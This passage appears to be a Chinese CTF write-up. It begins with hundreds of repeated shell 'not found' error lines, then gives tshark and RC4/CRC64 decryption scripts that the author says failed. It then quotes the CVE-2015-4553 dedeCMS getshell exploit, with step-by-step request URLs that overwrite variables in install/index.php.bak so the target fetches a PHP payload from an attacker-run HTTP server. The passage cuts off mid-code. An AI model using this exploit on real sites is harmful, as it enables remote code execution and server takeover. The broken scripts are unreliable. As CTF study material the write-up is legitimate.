./bin: 1894: 7650: not found
./bin: 1895: 7660: not found
./bin: 1896: 7670: not found
./bin: 1897: 7680: not found
./bin: 1898: 7690: not found
./bin: 1899: 76a0: not found
./bin: 1900: 76b0: not found
./bin: 1901: 76c0: not found
./bin: 1902: 76d0: not found
./bin: 1903: 76e0: not found
./bin: 1904: 76f0: not found
./bin: 1905: 7700: not found
./bin: 1906: 7710: not found
./bin: 1907: 7720: not found
./bin: 1908: 7730: not found
./bin: 1909: 7740: not found
./bin: 1910: 7750: not found
./bin: 1911: 7760: not found
./bin: 1912: 7770: not found
./bin: 1913: 7780: not found
./bin: 1914: 7790: not found
./bin: 1915: 77a0: not found
./bin: 1916: 77b0: not found
./bin: 1917: 77c0: not found
./bin: 1918: 77d0: not found
./bin: 1919: 77e0: not found
./bin: 1920: 77f0: not found
./bin: 1921: 7800: not found
./bin: 1922: 7810: not found
./bin: 1923: 7820: not found
./bin: 1924: 7830: not found
./bin: 1925: 7840: not found
./bin: 1926: 7850: not found
./bin: 1927: 7860: not found
./bin: 1928: 7870: not found
./bin: 1929: 7880: not found
./bin: 1930: 7890: not found
./bin: 1931: 78a0: not found
./bin: 1932: 78b0: not found
./bin: 1933: 78c0: not found
./bin: 1934: 78d0: not found
./bin: 1935: 78e0: not found
./bin: 1936: 78f0: not found
./bin: 1937: 7900: not found
./bin: 1938: 7910: not found
./bin: 1939: 7920: not found
./bin: 1940: 7930: not found
./bin: 1941: 7940: not found
./bin: 1942: 7950: not found
./bin: 1943: 7960: not found
./bin: 1944: 7970: not found
./bin: 1945: 7980: not found
./bin: 1946: 7990: not found
./bin: 1947: 79a0: not found
./bin: 1948: 79b0: not found
./bin: 1949: 79c0: not found
./bin: 1950: 79d0: not found
./bin: 1951: 79e0: not found
./bin: 1952: 79f0: not found
./bin: 1953: 7a00: not found
./bin: 1954: 7a10: not found
./bin: 1955: 7a20: not found
./bin: 1956: 7a30: not found
./bin: 1957: 7a40: not found
./bin: 1958: 7a50: not found
./bin: 1959: 7a60: not found
./bin: 1960: 7a70: not found
./bin: 1961: 7a80: not found
./bin: 1962: 7a90: not found
./bin: 1963: 7aa0: not found
./bin: 1964: 7ab0: not found
./bin: 1965: 7ac0: not found
./bin: 1966: 7ad0: not found
./bin: 1967: 7ae0: not found
./bin: 1968: 7af0: not found
./bin: 1969: 7b00: not found
./bin: 1970: 7b10: not found
./bin: 1971: 7b20: not found
./bin: 1972: 7b30: not found
./bin: 1973: 7b40: not found
./bin: 1974: 7b50: not found
./bin: 1975: 7b60: not found
./bin: 1976: 7b70: not found
./bin: 1977: 7b80: not found
./bin: 1978: 7b90: not found
./bin: 1979: 7ba0: not found
./bin: 1980: 7bb0: not found
./bin: 1981: 7bc0: not found
./bin: 1982: 7bd0: not found
./bin: 1983: 7be0: not found
./bin: 1984: 7bf0: not found
./bin: 1985: 7c00: not found
./bin: 1986: 7c10: not found
./bin: 1987: 7c20: not found
./bin: 1988: 7c30: not found
./bin: 1989: 7c40: not found
./bin: 1990: 7c50: not found
./bin: 1991: 7c60: not found
./bin: 1992: 7c70: not found
./bin: 1993: 7c80: not found
./bin: 1994: 7c90: not found
./bin: 1995: 7ca0: not found
./bin: 1996: 7cb0: not found
./bin: 1997: 7cc0: not found
./bin: 1998: 7cd0: not found
./bin: 1999: 7ce0: not found
./bin: 2000: 7cf0: not found
./bin: 2001: 7d00: not found
./bin: 2002: 7d10: not found
./bin: 2003: 7d20: not found
./bin: 2004: 7d30: not found
./bin: 2005: 7d40: not found
./bin: 2006: 7d50: not found
./bin: 2007: 7d60: not found
./bin: 2008: 7d70: not found
./bin: 2009: 7d80: not found
./bin: 2010: 7d90: not found
./bin: 2011: 7da0: not found
./bin: 2012: 7db0: not found
./bin: 2013: 7dc0: not found
./bin: 2014: 7dd0: not found
./bin: 2015: 7de0: not found
./bin: 2016: 7df0: not found
./bin: 2017: 7e00: not found
./bin: 2018: 7e10: not found
./bin: 2019: 7e20: not found
./bin: 2020: 7e30: not found
./bin: 2021: 7e40: not found
./bin: 2022: 7e50: not found
./bin: 2023: 7e60: not found
./bin: 2024: 7e70: not found
./bin: 2025: 7e80: not found
./bin: 2026: 7e90: not found
./bin: 2027: 7ea0: not found
./bin: 2028: 7eb0: not found
./bin: 2029: 7ec0: not found
./bin: 2030: 7ed0: not found
./bin: 2031: 7ee0: not found
./bin: 2032: 7ef0: not found
./bin: 2033: 7f00: not found
./bin: 2034: 7f10: not found
./bin: 2035: 7f20: not found
./bin: 2036: 7f30: not found
./bin: 2037: 7f40: not found
./bin: 2038: 7f50: not found
./bin: 2039: 7f60: not found
./bin: 2040: 7f70: not found
./bin: 2041: 7f80: not found
./bin: 2042: 7f90: not found
./bin: 2043: 7fa0: not found
./bin: 2044: 7fb0: not found
./bin: 2045: 7fc0: not found
./bin: 2046: 7fd0: not found
./bin: 2047: 7fe0: not found
./bin: 2048: 7ff0: not found
./bin: 2049: 8000: not found
./bin: 2050: 8010: not found
./bin: 2051: 8020: not found
./bin: 2052: 8030: not found
./bin: 2053: 8040: not found
./bin: 2054: 8050: not found
./bin: 2055: 8060: not found
./bin: 2056: 8070: not found
./bin: 2057: 8080: not found
./bin: 2058: 8090: not found
./bin: 2059: 80a0: not found
./bin: 2060: 80b0: not found
./bin: 2061: 80c0: not found
./bin: 2062: 80d0: not found
./bin: 2063: 80e0: not found
./bin: 2064: 80f0: not found
./bin: 2065: 8100: not found
./bin: 2066: 8110: not found
./bin: 2067: 8120: not found
./bin: 2068: 8130: not found
./bin: 2069: 8140: not found
./bin: 2070: 8150: not found
./bin: 2071: 8160: not found
./bin: 2072: 8170: not found
./bin: 2073: 8180: not found
./bin: 2074: 8190: not found
./bin: 2075: 81a0: not found
./bin: 2076: 81b0: not found
./bin: 2077: 81c0: not found
./bin: 2078: 81d0: not found
./bin: 2079: 81e0: not found
./bin: 2080: 81f0: not found
./bin: 2081: 8200: not found
./bin: 2082: 8210: not found
./bin: 2083: 8220: not found
./bin: 2084: 8230: not found
./bin: 2085: 8240: not found
./bin: 2086: 8250: not found
./bin: 2087: 8260: not found
./bin: 2088: 8270: not found
./bin: 2089: 8280: not found
./bin: 2090: 8290: not found
./bin: 2091: 82a0: not found
./bin: 2092: 82b0: not found
./bin: 2093: 82c0: not found
./bin: 2094: 82d0: not found
./bin: 2095: 82e0: not found
./bin: 2096: 82f0: not found
./bin: 2097: 8300: not found
./bin: 2098: 8310: not found
./bin: 2099: 8320: not found
./bin: 2100: 8330: not found
./bin: 2101: 8340: not found
./bin: 2102: 8350: not found
./bin: 2103: 8360: not found
./bin: 2104: 8370: not found
./bin: 2105: 8380: not found
./bin: 2106: 8390: not found
./bin: 2107: 83a0: not found
./bin: 2108: 83b0: not found
./bin: 2109: 83c0: not found
./bin: 2110: 83d0: not found
./bin: 2111: 83e0: not found
./bin: 2112: 83f0: not found
./bin: 2113: 8400: not found
./bin: 2114: 8410: not found
./bin: 2115: 8420: not found
./bin: 2116: 8430: not found
./bin: 2117: 8440: not found
./bin: 2118: 8450: not found
./bin: 2119: 8460: not found
./bin: 2120: 8470: not found
./bin: 2121: 8480: not found
./bin: 2122: 8490: not found
./bin: 2123: 84a0: not found
./bin: 2124: 84b0: not found
./bin: 2125: 84c0: not found
./bin: 2126: 84d0: not found
./bin: 2127: 84e0: not found
./bin: 2128: 84f0: not found
./bin: 2129: 8500: not found
./bin: 2130: 8510: not found
./bin: 2131: 8520: not found
./bin: 2132: 8530: not found
./bin: 2133: 8540: not found
./bin: 2134: 8550: not found
./bin: 2135: 8560: not found
./bin: 2136: 8570: not found
./bin: 2137: 8580: not found
./bin: 2138: 8590: not found
./bin: 2139: 85a0: not found
./bin: 2140: 85b0: not found
./bin: 2141: 85c0: not found
./bin: 2142: 85d0: not found
./bin: 2143: 85e0: not found
./bin: 2144: 85f0: not found
./bin: 2145: 8600: not found
./bin: 2146: 8610: not found
./bin: 2147: 8620: not found
./bin: 2148: 8630: not found
./bin: 2149: 8640: not found
./bin: 2150: 8650: not found
./bin: 2151: 8660: not found
./bin: 2152: 8670: not found
./bin: 2153: 8680: not found
./bin: 2154: 8690: not found
./bin: 2155: 86a0: not found
./bin: 2156: 86b0: not found
./bin: 2157: 86c0: not found
./bin: 2158: 86d0: not found
./bin: 2159: 86e0: not found
./bin: 2160: 86f0: not found
./bin: 2161: 8700: not found
./bin: 2162: 8710: not found
./bin: 2163: 8720: not found
./bin: 2164: 8730: not found
./bin: 2165: 8740: not found
./bin: 2166: 8750: not found
./bin: 2167: 8760: not found
./bin: 2168: 8770: not found
./bin: 2169: 8780: not found
./bin: 2170: 8790: not found
./bin: 2171: 87a0: not found
./bin: 2172: 87b0: not found
./bin: 2173: 87c0: not found
./bin: 2174: 87d0: not found
./bin: 2175: 87e0: not found
./bin: 2176: 87f0: not found
./bin: 2177: 8800: not found
./bin: 2178: 8810: not found
./bin: 2179: 8820: not found
./bin: 2180: 8830: not found
./bin: 2181: 8840: not found
./bin: 2182: 8850: not found
./bin: 2183: 8860: not found
./bin: 2184: 8870: not found
./bin: 2185: 8880: not found
./bin: 2186: 8890: not found
./bin: 2187: 88a0: not found
./bin: 2188: 88b0: not found
./bin: 2189: 88c0: not found
./bin: 2190: 88d0: not found
./bin: 2191: 88e0: not found
./bin: 2192: 88f0: not found
./bin: 2193: 8900: not found
./bin: 2194: 8910: not found
./bin: 2195: 8920: not found
./bin: 2196: 8930: not found
./bin: 2197: 8940: not found
./bin: 2198: 8950: not found
./bin: 2199: 8960: not found
./bin: 2200: 8970: not found
./bin: 2201: 8980: not found
./bin: 2202: 8990: not found
./bin: 2203: 89a0: not found
./bin: 2204: 89b0: not found
./bin: 2205: 89c0: not found
./bin: 2206: 89d0: not found
./bin: 2207: 89e0: not found
./bin: 2208: 89f0: not found
./bin: 2209: 8a00: not found
./bin: 2210: 8a10: not found
./bin: 2211: 8a20: not found
./bin: 2212: 8a30: not found
./bin: 2213: 8a40: not found
./bin: 2214: 8a50: not found
./bin: 2215: 8a60: not found
./bin: 2216: 8a70: not found
./bin: 2217: 8a80: not found
./bin: 2218: 8a90: not found
./bin: 2219: 8aa0: not found
./bin: 2220: 8ab0: not found
./bin: 2221: 8ac0: not found
./bin: 2222: 8ad0: not found
./bin: 2223: 8ae0: not found
./bin: 2224: 8af0: not found
./bin: 2225: 8b00: not found
./bin: 2226: 8b10: not found
./bin: 2227: 8b20: not found
./bin: 2228: 8b30: not found
./bin: 2229: 8b40: not found
./bin: 2230: 8b50: not found
./bin: 2231: 8b60: not found
./bin: 2232: 8b70: not found
./bin: 2233: 8b80: not found
./bin: 2234: 8b90: not found
./bin: 2235: 8ba0: not found
./bin: 2236: 8bb0: not found
./bin: 2237: 8bc0: not found
./bin: 2238: 8bd0: not found
./bin: 2239: 8be0: not found
./bin: 2240: 8bf0: not found
./bin: 2241: 8c00: not found
./bin: 2242: 8c10: not found
./bin: 2243: 8c20: not found
./bin: 2244: 8c30: not found
./bin: 2245: 8c40: not found
./bin: 2246: 8c50: not found
./bin: 2247: 8c60: not found
./bin: 2248: 8c70: not found
./bin: 2249: 8c80: not found
./bin: 2250: 8c90: not found
./bin: 2251: 8ca0: not found
./bin: 2252: 8cb0: not found
./bin: 2253: 8cc0: not found
./bin: 2254: 8cd0: not found
./bin: 2255: 8ce0: not found
./bin: 2256: 8cf0: not found
./bin: 2257: 8d00: not found
./bin: 2258: 8d10: not found
./bin: 2259: 8d20: not found
./bin: 2260: 8d30: not found
./bin: 2261: 8d40: not found
./bin: 2262: 8d50: not found
./bin: 2263: 8d60: not found
./bin: 2264: 8d70: not found
./bin: 2265: 8d80: not found
./bin: 2266: 8d90: not found
./bin: 2267: 8da0: not found
./bin: 2268: 8db0: not found
./bin: 2269: 8dc0: not found
./bin: 2270: 8dd0: not found
./bin: 2271: 8de0: not found
./bin: 2272: 8df0: not found
./bin: 2273: 8e00: not found
./bin: 2274: 8e10: not found
./bin: 2275: 8e20: not found
./bin: 2276: 8e30: not found
./bin: 2277: 8e40: not found
./bin: 2278: 8e50: not found
./bin: 2279: 8e60: not found
./bin: 2280: 8e70: not found
./bin: 2281: 8e80: not found
./bin: 2282: 8e90: not found
./bin: 2283: 8ea0: not found
./bin: 2284: 8eb0: not found
./bin: 2285: 8ec0: not found
./bin: 2286: 8ed0: not found
./bin: 2287: 8ee0: not found
./bin: 2288: 8ef0: not found
./bin: 2289: 8f00: not found
./bin: 2290: 8f10: not found
./bin: 2291: 8f20: not found
./bin: 2292: 8f30: not found
./bin: 2293: 8f40: not found
./bin: 2294: 8f50: not found
./bin: 2295: 8f60: not found
./bin: 2296: 8f70: not found
./bin: 2297: 8f80: not found
./bin: 2298: 8f90: not found
./bin: 2299: 8fa0: not found
./bin: 2300: 8fb0: not found
./bin: 2301: 8fc0: not found
./bin: 2302: 8fd0: not found
./bin: 2303: 8fe0: not found
./bin: 2304: 8ff0: not found
./bin: 2305: 9000: not found
./bin: 2306: 9010: not found
./bin: 2307: 9020: not found
./bin: 2308: 9030: not found
./bin: 2309: 9040: not found
./bin: 2310: 9050: not found
./bin: 2311: 9060: not found
./bin: 2312: 9070: not found
./bin: 2313: 9080: not found
./bin: 2314: 9090: not found
./bin: 2315: 90a0: not found
./bin: 2316: 90b0: not found
./bin: 2317: 90c0: not found
./bin: 2318: 90d0: not found
./bin: 2319: 90e0: not found
./bin: 2320: 90f0: not found
./bin: 2321: 9100: not found
./bin: 2322: 9110: not found
./bin: 2323: 9120: not found
./bin: 2324: 9130: not found
./bin: 2325: 9140: not found
./bin: 2326: 9150: not found
./bin: 2327: 9160: not found
./bin: 2328: 9170: not found
./bin: 2329: 9180: not found
./bin: 2330: 9190: not found
./bin: 2331: 91a0: not found
./bin: 2332: 91b0: not found
./bin: 2333: 91c0: not found
./bin: 2334: 91d0: not found
./bin: 2335: 91e0: not found
./bin: 2336: 91f0: not found
./bin: 2337: 9200: not found
./bin: 2338: 9210: not found
./bin: 2339: 9220: not found
./bin: 2340: 9230: not found
./bin: 2341: 9240: not found
./bin: 2342: 9250: not found
./bin: 2343: 9260: not found
./bin: 2344: 9270: not found
./bin: 2345: 9280: not found
./bin: 2346: 9290: not found
./bin: 2347: 92a0: not found
./bin: 2348: 92b0: not found
./bin: 2349: 92c0: not found
./bin: 2350: 92d0: not found
./bin: 2351: 92e0: not found
./bin: 2352: 92f0: not found
./bin: 2353: 9300: not found
./bin: 2354: 9310: not found
./bin: 2355: 9320: not found
./bin: 2356: 9330: not found
./bin: 2357: 9340: not found
./bin: 2358: 9350: not found
./bin: 2359: 9360: not found
./bin: 2360: 9370: not found
./bin: 2361: 9380: not found
./bin: 2362: 9390: not found
./bin: 2363: 93a0: not found
./bin: 2364: 93b0: not found
./bin: 2365: 93c0: not found
./bin: 2366: 93d0: not found
./bin: 2367: 93e0: not found
./bin: 2368: 93f0: not found
./bin: 2369: 9400: not found
./bin: 2370: 9410: not found
./bin: 2371: 9420: not found
./bin: 2372: 9430: not found
./bin: 2373: 9440: not found
./bin: 2374: 9450: not found
./bin: 2375: 9460: not found
./bin: 2376: 9470: not found
./bin: 2377: 9480: not found
./bin: 2378: 9490: not found
./bin: 2379: 94a0: not found
./bin: 2380: 94b0: not found
./bin: 2381: 94c0: not found
./bin: 2382: 94d0: not found
./bin: 2383: 94e0: not found
./bin: 2384: 94f0: not found
./bin: 2385: 9500: not found
./bin: 2386: 9510: not found
./bin: 2387: 9520: not found
./bin: 2388: 9530: not found
./bin: 2389: 9540: not found
./bin: 2390: 9550: not found
./bin: 2391: 9560: not found
./bin: 2392: 9570: not found
./bin: 2393: 9580: not found
./bin: 2394: 9590: not found
./bin: 2395: 95a0: not found
./bin: 2396: 95b0: not found
./bin: 2397: 95c0: not found
./bin: 2398: 95d0: not found
./bin: 2399: 95e0: not found
./bin: 2400: 95f0: not found
./bin: 2401: 9600: not found
./bin: 2402: 9610: not found
./bin: 2403: 9620: not found
./bin: 2404: 9630: not found
./bin: 2405: 9640: not found
./bin: 2406: 9650: not found
./bin: 2407: 9660: not found
./bin: 2408: 9670: not found
./bin: 2409: 9680: not found
./bin: 2410: 9690: not found
./bin: 2411: 96a0: not found
./bin: 2412: 96b0: not found
./bin: 2413: 96c0: not found
./bin: 2414: 96d0: not found
./bin: 2415: 96e0: not found
./bin: 2416: 96f0: not found
./bin: 2417: 9700: not found
./bin: 2418: 9710: not found
./bin: 2419: 9720: not found
./bin: 2420: 9730: not found
./bin: 2421: 9740: not found
./bin: 2422: 9750: not found
./bin: 2423: 9760: not found
./bin: 2424: 9770: not found
./bin: 2425: 9780: not found
./bin: 2426: 9790: not found
./bin: 2427: 97a0: not found
./bin: 2428: 97b0: not found
./bin: 2429: 97c0: not found
./bin: 2430: 97d0: not found
./bin: 2431: 97e0: not found
./bin: 2432: 97f0: not found
./bin: 2433: 9800: not found
./bin: 2434: 9810: not found
./bin: 2435: 9820: not found
./bin: 2436: 9830: not found
./bin: 2437: 9840: not found
./bin: 2438: 9850: not found
./bin: 2439: 9860: not found
./bin: 2440: 9870: not found
./bin: 2441: 9880: not found
./bin: 2442: 9890: not found
./bin: 2443: 98a0: not found
./bin: 2444: 98b0: not found
./bin: 2445: 98c0: not found
./bin: 2446: 98d0: not found
./bin: 2447: 98e0: not found
./bin: 2448: 98f0: not found
./bin: 2449: 9900: not found
./bin: 2450: 9910: not found
./bin: 2451: 9920: not found
./bin: 2452: 9930: not found
./bin: 2453: 9940: not found
./bin: 2454: 9950: not found
./bin: 2455: 9960: not found
./bin: 2456: 9970: not found
./bin: 2457: 9980: not found
./bin: 2458: 9990: not found
./bin: 2459: 99a0: not found
./bin: 2460: 99b0: not found
./bin: 2461: 99c0: not found
./bin: 2462: 99d0: not found
./bin: 2463: 99e0: not found
./bin: 2464: 99f0: not found
./bin: 2465: 9a00: not found
./bin: 2466: 9a10: not found
./bin: 2467: 9a20: not found
./bin: 2468: 9a30: not found
./bin: 2469: 9a40: not found
./bin: 2470: 9a50: not found
./bin: 2471: 9a60: not found
./bin: 2472: 9a70: not found
./bin: 2473: 9a80: not found
./bin: 2474: 9a90: not found
./bin: 2475: 9aa0: not found
./bin: 2476: 9ab0: not found
./bin: 2477: 9ac0: not found
./bin: 2478: 9ad0: not found
./bin: 2479: 9ae0: not found
./bin: 2480: 9af0: not found
./bin: 2481: 9b00: not found
./bin: 2482: 9b10: not found
./bin: 2483: 9b20: not found
./bin: 2484: 9b30: not found
./bin: 2485: 9b40: not found
./bin: 2486: 9b50: not found
./bin: 2487: 9b60: not found
./bin: 2488: 9b70: not found
./bin: 2489: 9b80: not found
./bin: 2490: 9b90: not found
./bin: 2491: 9ba0: not found
./bin: 2492: 9bb0: not found
./bin: 2493: 9bc0: not found
./bin: 2494: 9bd0: not found
./bin: 2495: 9be0: not found
./bin: 2496: 9bf0: not found
./bin: 2497: 9c00: not found
./bin: 2498: 9c10: not found
./bin: 2499: 9c20: not found
./bin: 2500: 9c30: not found
./bin: 2501: 9c40: not found
./bin: 2502: 9c50: not found
./bin: 2503: 9c60: not found
./bin: 2504: 9c70: not found
./bin: 2505: 9c80: not found
./bin: 2506: 9c90: not found
./bin: 2507: 9ca0: not found
./bin: 2508: 9cb0: not found
./bin: 2509: 9cc0: not found
./bin: 2510: 9cd0: not found
./bin: 2511: 9ce0: not found
./bin: 2512: 9cf0: not found
./bin: 2513: 9d00: not found
./bin: 2514: 9d10: not found
./bin: 2515: 9d20: not found
./bin: 2516: 9d30: not found
./bin: 2517: 9d40: not found
./bin: 2518: 9d50: not found
./bin: 2519: 9d60: not found
./bin: 2520: 9d70: not found
./bin: 2521: 9d80: not found
./bin: 2522: 9d90: not found
./bin: 2523: 9da0: not found
./bin: 2524: 9db0: not found
./bin: 2525: 9dc0: not found
./bin: 2526: 9dd0: not found
./bin: 2527: 9de0: not found
./bin: 2528: 9df0: not found
./bin: 2529: 9e00: not found
./bin: 2530: 9e10: not found
./bin: 2531: 9e20: not found
./bin: 2532: 9e30: not found
./bin: 2533: 9e40: not found
./bin: 2534: 9e50: not found
./bin: 2535: 9e60: not found
./bin: 2536: 9e70: not found
./bin: 2537: 9e80: not found
./bin: 2538: 9e90: not found
./bin: 2539: 9ea0: not found
./bin: 2540: 9eb0: not found
./bin: 2541: 9ec0: not found
./bin: 2542: 9ed0: not found
./bin: 2543: 9ee0: not found
./bin: 2544: 9ef0: not found
./bin: 2545: 9f00: not found
./bin: 2546: 9f10: not found
./bin: 2547: 9f20: not found
./bin: 2548: 9f30: not found
./bin: 2549: 9f40: not found
./bin: 2550: 9f50: not found
./bin: 2551: 9f60: not found
```

服务器为 172.18.0.2 ，客户端为 172.18.0.3

因为题目给了与时间戳有关，写个脚本用 tshark 给提取出来

```
@echo
 off

echo
 Extracting data...

tshark -r .\output.pcap -Y 
"tcp && frame.number > 11"
 -T 
"fields"
 -e 
"frame"
 -e 
"frame.time_epoch"
 -e 
"data.data"
 --disable-protocol 
"http"
 >
 data.txt

echo
 Extracting frames...

tshark -r .\output.pcap -Y 
"tcp && frame.number > 11"
 -T 
"fields"
 -e 
"frame"
 -e 
"frame.time_epoch"
 --disable-protocol 
"http"
 >
 frame.txt

echo
 Extracting time...

tshark -r .\output.pcap -Y 
"tcp && frame.number > 11"
 -T 
"fields"
 -e 
"frame.time_epoch"
 --disable-protocol 
"http"
 >
 time.txt
```

这样就能够提取出来三个文件（主要是为了对应分析才提取的三个文件）

先写一个脚本提取内容

```
from
 pprint 
import
 pprint

data_with_time 
=
 []

def
 process_data
():

 with
 open
(
"data.txt"
) 
as
 f:

 for
 line 
in
 f:

 line_data 
=
 line.split(
"
\t
"
)

 if
 len
(line_data) 
!=
 3
 or
 line_data[
-
1
] 
==
 "
\n
"
:

 continue

 data_with_time.append((line_data[
1
].split(
"."
)[
0
][
2
:], line_data[
2
].replace(
"
\n
"
, 
""
)))

 

 pprint(data_with_time)
```

然后我们的逆向大佬 Jeremiah 根据题目的 CRC64 写了个程序

```
#include
 <time.h>

#include
 <stdio.h>

#include
 <stdint.h>

#include
 <string.h>

#define
 size
 256

unsigned
 char
 sbox
[
257
]
=
{
0
};

//初始化s表

void
 init_sbox
(
unsigned
 char*
key
){

 unsigned
 int
 i,j,k;

 int
 tmp;

 

 for
(i
=
0
;i
<
size;i
++
){

 sbox
[i]
=
i;

 }

 

 j
=
k
=
0
;

 for
(i
=
0
;i
<
size;i
++
){

 tmp
=
sbox
[i];

 j
=
(j
+
tmp
+
key
[k])
%
size;

 sbox
[i]
=
sbox
[j];

 sbox
[j]
=
tmp;

 if
(
++
k
>=
strlen
((
char*
)key))k
=
0
;

 }

}

//加解密函数

void
 rc4_dec
(
unsigned
 char*
key
,
unsigned
 char*
data
){

 int
 i,j,k,R,tmp;

 

 init_sbox
(key);

 

 j
=
k
=
0
; 

 for
(i
=
0
;i
<
strlen
((
char*
)data);i
++
){

 j
=
(j
+
1
)
%
size;

 k
=
(k
+
sbox
[j])
%
size;

 

 tmp
=
sbox
[j];

 sbox
[j]
=
sbox
[k];

 sbox
[k]
=
tmp;

 

 R
=
sbox
[(
sbox
[j]
+
sbox
[k])
%
size];

 

 data
[i]
^=
R;

 } 

}

int64_t
 CRC64
(
char*
 buffer
){

 uint64_t
 delta 
=
 0x
42F0E1EBA9EA3693
LL
;

 int64_t
 result 
=
 0
;

 for
(
int
 i 
=
 0
; i 
<
 40
; i
++
){

 result 
=
 (
int64_t
)
buffer
[i] 
<<
 56
;

 for
(
int
 j 
=
 0
 ; j 
<
 8
; j
++
){

 result 
=
 (
2
 *
 result) 
^
 (result 
>>
 63
) 
&
 delta;

 }

 }

 return
 result;

}

char*
 GenerateKey
(
char*
 key
, 
char*
 timestamp
){

 strcat
(key, timestamp);

 return
 key;

}

void
 db2char
(
double
 src
, 
char*
 dst
){

 int64_t
 temp 
=
 (
int64_t
)src;

 for
(
int
 i 
=
 0
; i 
<
 8
; i
++
){

 char
 tmp;

 tmp 
=
 (
char
)temp;

 dst
[i] 
=
 tmp;

 temp 
=
 temp 
>>
 8
;

 }

}

int
 main
(){

 char
 key
[]
 =
 "V6h9A_wyEE6YLFiAtxY4W601RkBQIsLn"
;

 char
 data
[]
 =
 "f694fa558ef96ff34410143aa6f54a1b62a1130f68fda83e"
;

 // 定义timestamp时间戳

 double
 timestamp 
=
 1733155314.075389000
;

 char
 temptime
[
8
];

 db2char
(timestamp, temptime);

 GenerateKey
(key, temptime);

 CRC64
(key);

 rc4_dec
(key, data);

 for
(
int
 i 
=
 0
 ; i 
<
 strlen
(data); i
++
){

 printf
(
"
%c
"
, 
data
[i]);

 }

 return
 0
;

}
```

但是我们没有能够得到有意义的内容……而且我数据处理是在 Python 中的，于是我考虑到的是使用 Python 调用 C 函数

```
import
 os

from
 utils 
import
 process_data

from
 ctypes 
import
 c_char_p, c_int, 
POINTER
, 
CDLL
, c_double

# LIB = CDLL(os.path.join(os.getcwd(), "lib.dll"))

LIB
.call.argtypes 
=
 [c_char_p, c_double]

def
 dec
(stream: 
str
, ts: 
float
):

 result 
=
 c_char_p()

 LIB
.call(result, c_double(ts), c_char_p(stream.encode(
"utf-8"
)))

 return
 result

 

if
 __name__
 ==
 "__main__"
:

 result 
=
 []

 data 
=
 process_data()

 for
 _ 
in
 data:

 ts 
=
 _[
0
]

 stream 
=
 _[
1
]

 result 
=
 ""

 result.append(dec(stream, ts))

 print
(result)

 with
 open
(
"artifact"
, 
"wb"
) 
as
 f:

 f.write(
""
.join(result).encode())
```

摆了……

### backup

可以看到使用的 CMS 是 dedeCMS 5.7-SP2，我们搜到了一个 CVE-2015-4553 ，这里写的版本是 dedecms 5.7-sp1，我们想试试 sp2 能不能用

```
==========================

# Exploit Title: Dedecms variable coverage leads to getshell

# Date: 26-06-2015

# Vendor Homepage: http://www.dedecms.com/]

# Version: dedecms 5.7-sp1 and all old version

# CVE : CVE-2015-4553

===========================

[CVE-2015-4553]Dedecms variable coverage leads to getshell

#############################################################################

#

# DBAPPSECURITY LIMITED http://www.dbappsecurity.com.cn/

#

#############################################################################

#

# CVE ID: CVE-2015-4553

# Subject: Dedecms variable coverage leads to getshell

# Author: zise

# Date: 06.17.2015

#############################################################################

Introduction:

========

dedecms Open source cms

Extensive application

Influence version

Newest dedecms 5.7-sp1 and all old version

Remote getshell

Details:

=======

After the default installation of dedecms

Installation directory

/install/index.php

or

/install/index.php.bak

/install/index.php //run iis apache exploit

/install/index.php.bak //run apache exploit

Code analysis

/install/index.php.bak?install_demo_name=aaaa&insLockfile=bbbb

#############################################################################

17 $install_demo_name = 'dedev57demo.txt';

18 $insLockfile = dirname(__FILE__).'/install_lock.txt';

here $install_demo_name and $insLockfile definition

// echo $install_demo_name; printf dedev57demo.txt

29 foreach(Array('_GET','_POST','_COOKIE') as $_request)

30 {

31 foreach($$_request as $_k => $_v) ${$_k} = RunMagicQuotes($_v);

32 }

// echo $install_demo_name; printf aaaa

$install_demo_name by variable coverage

The same

17 $install_demo_name = 'dedev57demo.txt';

18 $insLockfile = dirname(__FILE__).'/install_lock.txt';

variable coverage

#############################################################################

GETSHELL Step 1 Clear file contents config_update.php

#############################################################################

config_update.php

13 $updateHost = 'http://updatenew.dedecms.com/base-v57/';

14 $linkHost = 'http://flink.dedecms.com/server_url.php';

In order to obtain the webshell need to control $updateHost

So the use of variable coverags cleared config_update.php

http://192.168.204.135/install/index.php.bak

?step=11

&insLockfile=a

&s_lang=a

&install_demo_name=../data/admin/config_update.php

index.php.bak

373 else if($step==11)

374 {

375 require_once('../data/admin/config_update.php');

376 $rmurl = $updateHost."dedecms/demodata.{$s_lang}.txt";

377

378 $sql_content = file_get_contents($rmurl);

379 $fp = fopen($install_demo_name,'w');

380 if(fwrite($fp,$sql_content))

381 echo '&nbsp; <font color="green">[√]</font> 存在(您可以选择安装进行体验)';

382 else

383 echo '&nbsp; <font color="red">[×]</font> 远程获取失败';

384 unset($sql_content);

385 fclose($fp);

386 exit();

387 }

###

HTTP/1.1 200 OK

Date: Wed, 17 Jun 2015 06:55:23 GMT

Server: Apache/2.4.12

X-Powered-By: PHP/5.6.6

Vary: User-Agent

Content-Length: 55

Keep-Alive: timeout=5, max=100

Connection: Keep-Alive

Content-Type: text/html; charset=utf-8

 <font color="red">[×]</font> 远程获取失败

 ###

###After execution file 0 byte ~ho~year~####

2015/06/17 14:55 0 config_update.php

 1 file 0 byte

GETSHELL Step 2

#############################################################################

Create local HTTP services

zise:tmp zise$ ifconfig en0

en0: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500

inet 119.253.3.18 netmask 0xffffff00 broadcast

zise:tmp zise$ mkdir "dedecms"

zise:tmp zise$ cd dedecms/

zise:dedecms zise$ echo "<?php phpinfo();?>" > demodata.a.txt

zise:dedecms zise$ cd ../

zise:tmp zise$ python -m SimpleHTTPServer

Serving HTTP on 0.0.0.0 port 8000 ...

192.168.204.135 - - [17/Jun/2015 15:11:18] "GET /dedecms/demodata.a.txt HTTP/1.0" 200 -

####

http://192.168.204.135/install/index.php.bak

?step=11

&insLockfile=a

&s_lang=a

&install_demo_name=hello.php

&updateHost=http://119.253.3.18:8000/

####

HTTP/1.1 200 OK

Date: Wed, 17 Jun 2015 07:11:18 GMT

Server: Apache/2.4.12

X-Powered-By: PHP/5.6.6

Vary: Accept-Encoding,User-Agent

Content-Length: 81

Keep-Alive: timeout=5, max=100

Connection: Keep-Alive

Content-Type: text/html; charset=utf-8

 <font color="green">[√]</font> 存在(您可以选择安装进行体验)

index.php.bak

373 else if($step==11)

374 {

375 require_once('../data/admin/config_update.php');

376 $rmurl = $updateHost."dedecms/demodata.{$s_lang}.txt";

377

378 $sql_content = file_get_contents($rmurl);

379 $fp = fopen($install_demo_name,'w');

